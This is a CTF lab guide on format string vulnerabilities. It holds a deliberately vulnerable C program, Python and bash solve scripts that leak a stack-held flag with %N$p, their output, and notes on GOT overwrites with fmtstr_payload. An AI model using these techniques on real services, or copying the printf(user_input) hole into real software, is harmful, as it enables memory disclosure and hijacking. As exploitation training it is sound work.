# Format string vulnerabilities

> **Category:** PWN · Format string · **Difficulty:** Beginner → Advanced · **Owner:** P3 · **Lab demo:** `solves/s04_format_string.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [Stack canary bypass](../stack-canary-bypass/README.md) · [ret2libc (leak libc, return to system)](../ret2libc/README.md)
> **Practice first:** exercise P04 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** `printf(user_input)`: format specifiers in your input read (`%p`, `%s`) and even write (`%n`) memory.
- **Objective:** Leak secrets/addresses from the stack, or write to memory (GOT overwrite).
- **Concepts:** Variadic arguments, x86-64 calling convention (args 1–5 in registers, then stack), positional specifiers `%N$p`.
- **Typical difficulty:** Beginner (leak) to Advanced (arbitrary write).

## Recognition

- Input echoed back; `%p.%p.%p` returns hex values; `%s` crashes.
- Source: `printf(buf)` without a format string; compiler warning `format not a string literal`.

## Prerequisites

- On x86-64 Linux, `%1$p`–`%5$p` are registers rsi, rdx, rcx, r8, r9; `%6$p` onward are stack words.
- `%N$s` dereferences the N-th argument as a string pointer; `%n` writes the number of printed characters.
- Stack words are 8-byte little-endian: text shows reversed per word.

## Tools

| Tool | When / why | Key command |
|---|---|---|
| pwntools | Talk to the process/server, pack addresses, find gadgets | `from pwn import *; p64(addr); process('./chall')` |
| pwntools `fmtstr_payload` | Builds %n write payloads | `fmtstr_payload(offset, {exe.got.puts: exe.sym.win})` |
| gdb + pwndbg/GEF | See registers/stack at the crash, check offsets | `gdb ./chall` → `cyclic 200` → `r` → `cyclic -l $rsp` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)
- Quick leak loop: send `%{i}$p` for i in 1..40 (see the worked example)

## Solving workflow

1. Confirm with `AAAA%p.%p.%p.%p.%p.%p.%p.%p`.
2. Find your input's position: the index where `0x41414141` appears.
3. Leak: dump `%i$p` for many i; decode words as little-endian text, or recognise canaries (end in 00) and addresses (0x7f… libc/stack, 0x55…/0x40… binary).
4. Write: with your input position, use `fmtstr_payload` to overwrite a GOT entry or return address.
5. Reconnect if the program only allows one input (leaks per connection).

## Worked example (verified in the local lab)

The flag is read into a stack buffer, then the user's input is passed to `printf` as the format.

Challenge files (`public/04/`): `04_format_string.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/04_format_string.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/04_format_string.c`_

```c
#include "common.h"
/* The flag sits in a stack buffer; user input is used as the printf format. */
int main(void) {
    setup();
    char secret[64] = {0};
    char input[64];
    FILE *fp = fopen("flag.txt", "r");
    if (!fp) { puts("flag.txt missing"); return 1; }
    fgets(secret, sizeof secret, fp);
    printf("Echo service. Say something: ");
    fgets(input, sizeof input, stdin);
    printf(input);                     /* format string bug */
    puts("");
    return 0;
}
```
<!-- END lab-source src/04_format_string.c -->

<!-- BEGIN demo-code s04 -->
_File: `challenges/pwn/scripts/lab/solves/s04_format_string.py`_

```python
"""04 Format string: printf(input) prints stack words with %p; the flag buffer is on the stack."""
from common import start, step, show, done, find_flag
from pwn import p64

step("Leak stack words 6..30 with positional %N$p (args 1-5 are registers on x86-64)")
leaked = b""
for i in range(6, 31):
    _, io = start("04")
    io.sendlineafter(b"something: ", f"%{i}$p".encode())
    word = io.recvline().strip()
    io.close()
    if word.startswith(b"0x"):
        chunk = p64(int(word, 16))
        text = chunk.rstrip(b"\x00").rstrip(b"\n")   # the flag line ends with a newline from fgets
        if text and all(32 <= c < 127 for c in text):
            print(f"    %{i}$p = {word.decode():20} -> {chunk!r}")
            leaked += chunk
step("Little-endian words joined in order")
show("leaked text", leaked)
done(find_flag(leaked))
```
<!-- END demo-code s04 -->

Output of the verified run:

<!-- BEGIN demo-output s04 -->
```text
$ python3 solves/s04_format_string.py
[*] Leak stack words 6..30 with positional %N$p (args 1-5 are registers on x86-64)
    %8$p = 0x7265707b47414c46   -> b'FLAG{per'
    %9$p = 0x725f705f746e6563   -> b'cent_p_r'
    %10$p = 0x6568745f73646165   -> b'eads_the'
    %11$p = 0xa7d6b636174735f    -> b'_stack}\n'
    %16$p = 0xa7024363125        -> b'%16$p\n\x00\x00'
[*] Little-endian words joined in order
    leaked text: b'FLAG{percent_p_reads_the_stack}\n%16$p\n\x00\x00'
[+] FLAG: FLAG{percent_p_reads_the_stack}
```
<!-- END demo-output s04 -->

**Why it works:** the flag buffer occupies stack words 8–11, so `%8$p`…`%11$p` print it as little-endian 64-bit integers.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s04 -->
_File: `challenges/pwn/scripts/lab/solves/s04_format_string.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 04 Format string from a Kali terminal: leak %N$p one position per run, decode each word as little-endian text.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
cd ../public/04
out=""
for i in $(seq 6 20); do
  w=$(echo "%$i\$p" | ./chall | grep -o '0x[0-9a-f]*' | head -1 || true)
  [ -z "$w" ] && continue
  txt=$(printf '%016x' "$w" | fold -w2 | tac | tr -d '\n' | xxd -r -p | tr -d '\0\n')   # reverse the 8 bytes (little-endian)
  if [[ -n "$txt" && "$txt" =~ ^[[:print:]]+$ && "$txt" != *%* ]]; then echo "    %$i\$p = $w -> $txt"; out+="$txt"; fi
done
echo "[*] joined: $out"
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' <<<"$out" | head -1)"
```
<!-- END demo-kali s04 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s04 -->
```text
$ bash solves/s04_format_string.sh
%8$p = 0x7265707b47414c46 -> FLAG{per
    %9$p = 0x725f705f746e6563 -> cent_p_r
    %10$p = 0x6568745f73646165 -> eads_the
    %11$p = 0xa7d6b636174735f -> _stack}
[*] joined: FLAG{percent_p_reads_the_stack}
[+] FLAG: FLAG{percent_p_reads_the_stack}
```
<!-- END demo-kali-output s04 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Counting arguments from 0 or forgetting the 5 register arguments.
- Using `%s` on a non-pointer (crash).
- Input length limits: positional `%N$p` is shorter than many `%p`.

### Advanced techniques and variations

- Arbitrary read: put an address in your input and use `%N$s`.
- Arbitrary write with `%hhn` byte by byte; GOT overwrite with Partial RELRO.
- Blind format strings (no output): leak via timing/crash.

## Quick reference

| Clue / situation | First action |
|---|---|
| `%p` prints hex | Format string |
| Need input position | `AAAAAAAA%N$p` → 0x4141414141414141 |
| Leak canary/libc | `%N$p` per index |
